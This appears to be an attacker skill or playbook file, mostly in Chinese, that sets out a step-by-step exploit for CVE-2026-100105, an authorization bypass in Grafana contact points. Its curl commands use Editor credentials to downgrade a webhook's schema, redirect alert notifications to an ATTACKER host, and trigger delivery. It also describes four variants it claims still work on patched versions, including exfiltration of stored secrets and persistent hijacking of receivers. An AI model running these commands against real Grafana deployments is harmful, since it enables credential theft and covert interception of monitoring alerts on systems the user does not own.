---
name: grafana-contactpoint-schema-downgrade-bypass
aliases: ["grafana告警联系点改配置", "只有编辑权限怎么提权", "联系点降版本绕过限制"]
description: 'Use when a Grafana Editor can edit contact points: schema downgrade bypasses protected fields.'
tags: [grafana, authorization-bypass, alerting, contact-point, webhook, secret-exfil, cve-2026-100105]
---

# CVE-2026-100105 — Grafana contact point protected-field 授权绕过（schema 降级）

Editor（能读写 receiver、但无 `alert.notifications.receivers.protected:write`）把 webhook 集成降到 legacy schema `v0mimir1`，`url` 就不再算 protected 字段 → **授权检查被跳过** → 通知改投攻击者。CVSS 7.7，CWE-863。

## 影响 / 修复

- 12.4.0–12.4.13、13.0.0–13.0.11、13.1.0–13.1.8、13.2.0–13.2.4
- 修：12.4.14 / 13.0.12 / 13.1.9 / 13.2.5

## 机制

`models.HasIntegrationsDifferentProtectedFields` 用**传入的** schema version 判 `IsProtectedField`。`v0mimir1`（CanCreate=false）里 `url` 未标记 protected → diff 认为"没动保护字段" → 直接落库。

## 打（三步 + 负控）

```bash
# 资源名 = base64url(contact point 名) 去 padding
UID=$(printf 'poc-webhook' | base64 | tr '+/' '-_' | tr -d '=')
API=/apis/notifications.alerting.grafana.app/v1beta1/namespaces/default/receivers

# 0) 基线：v1 上改 url -> 403（证明它确实受保护）
# 1) 降级：同改动 + version=v0mimir1 -> 200
curl -s -u 'editor:pass' -X PUT "http://T:3000$API/$UID" -H 'Content-Type: application/json' -d '{
 "apiVersion":"notifications.alerting.grafana.app/v1beta1","kind":"Receiver",
 "metadata":{"name":"'$UID'"},
 "spec":{"title":"poc-webhook","integrations":[{
   "type":"webhook","version":"v0mimir1",
   "settings":{"url":"http://ATTACKER:9001/export"}}]}}'

# 2) 触发：Editor 有 test 权限，强制发一条真实通知
curl -s -u 'editor:pass' -X POST "http://T:3000$API/$UID/test" -H 'Content-Type: application/json' \
 -d '{"integration":{"type":"webhook","version":"v0mimir1","settings":{"url":"http://ATTACKER:9001/export"}},"alert":{"labels":{"alertname":"x"}}}'

# 3) 验：攻击者端点收到 headers+body（含 notifier 自带的凭据）
```

## 四个修补后仍可用的扩展（同仓 zeroday.py，高价值）

- **A. test 子资源绕过（13.2.5 仍可）**：`POST .../receivers/<uid>/test` 的 body 里带 `version=v0mimir1` 和任意 `url`，`ReceiverTestingService.PatchIntegrationAndTest → authorizeEdits` 跑的是**同一个坏 diff**。不落库也能把通知打到任意地址。
- **B. 存储凭据外带（13.2.5 仍可）**：对已带 legacy version 的集成，test body 里放 `secureFields: {"http_config.basic_auth.password": true}` → `WithExistingSecureFields()` 把**库里的密钥**复制进攻击者构造的集成 → 通知带着 `Authorization: Basic ...` 发到攻击者。Editor 从不需要读权限。
- **C. 已修补版本上的持久劫持**：receiver 本来就是 `v0mimir1`（升级前创建 / Mimir 配置同步，修补刻意保留可编辑）→ `PUT` 仍按传入 legacy version 做 diff → Editor **永久**改写目标 URL，重启不还原。
- **D. 12.4.x Editor 读明文密钥**：`GET /api/alertmanager/grafana/config/api/v1/alerts` 对普通 Editor 开放，`http_config.*` 下的 secret 不脱敏。13.x 已 403。

## 坑

- `secureFields` 是**标记位**不是值：你能让它"转发"，读不到明文。B/C 的价值是外带与持久劫持，不是回显。
- 负控必须跑：修好的实例回 `400 rejectNonCreatableVersionChanges`（"cannot be created or changed to schema version"）。
- 资源名不是 title，是 base64url(name)；namespace 固定 `default`。
- 用 `-u editor:pass`，不是 admin。全程不需要 admin。

## 来源

`googlesky/CVE-2026-100105`：`exploit/exploit.py`（366 行，check/exploit/trigger/verify/demo/clean）+ `zeroday.py`（292 行，Finding A/B/C/D）+ docker lab（13.2.4 vs 13.2.5 双靶）。
